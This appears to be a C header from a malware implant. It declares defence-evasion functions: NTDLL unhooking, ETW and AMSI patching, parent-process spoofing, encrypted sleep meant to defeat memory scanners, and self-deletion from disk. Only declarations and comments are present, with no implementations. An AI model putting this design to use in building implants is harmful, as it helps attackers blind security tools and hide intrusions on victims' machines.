#ifndef _EVASION_H
#define _EVASION_H

#include "common.h"

// =============================================
// NTDLL Unhooking - Replace hooked .text section
// =============================================
BOOL UnhookNtdll(VOID);

// =============================================
// ETW Bypass - Patch ETW event writing functions
// =============================================
BOOL PatchEtw(VOID);

// =============================================
// AMSI Bypass - Patch AMSI scanning functions
// =============================================
BOOL PatchAmsi(VOID);

// =============================================
// Run all evasion techniques
// =============================================
BOOL RunAllEvasion(VOID);

// =============================================
// PPID Spoofing - Open explorer.exe for use as spoofed parent process
// Caller must CloseHandle() the returned handle when done
// =============================================
HANDLE GetSpoofParentHandle(VOID);

// Create a process with a spoofed parent (explorer.exe) and BlockDLLs
// mitigation policy. Falls back to a plain CreateProcess on failure.
BOOL CreateProcessSpoofed(IN LPCSTR lpApplicationName, IN LPSTR lpCommandLine,
                          IN DWORD dwCreationFlags, OUT PROCESS_INFORMATION* pPi);

// =============================================
// Private Heap — isolates implant allocations from CRT heap
// Call ImplantHeapInit() once at startup before any ImplantAlloc calls
// =============================================
BOOL  ImplantHeapInit(VOID);
PVOID ImplantAlloc(SIZE_T size);
VOID  ImplantFree(PVOID ptr);

// =============================================
// Sleep Masking - XOR private heap before sleep, restore after
// Defeats in-memory scanners (BeaconEye, Moneta) during idle periods
// =============================================
VOID MaskedSleep(DWORD dwMs);

// =============================================
// Foliage Sleep Obfuscation - RC4-encrypt whole image + sleep via APC chain
// Returns TRUE if the chain ran and performed the wait, FALSE otherwise
// (caller should fall back to another wait mechanism).
// =============================================
BOOL FoliageSleep(DWORD dwMs);

// =============================================
// Self-Delete On Exit - rename the running EXE and mark it delete-pending
// so no payload file remains on disk after the process exits.
// Must only be called from the main EXE entry point (not DLL mode).
// =============================================
BOOL SelfDeleteOnExit(VOID);

#endif // _EVASION_H
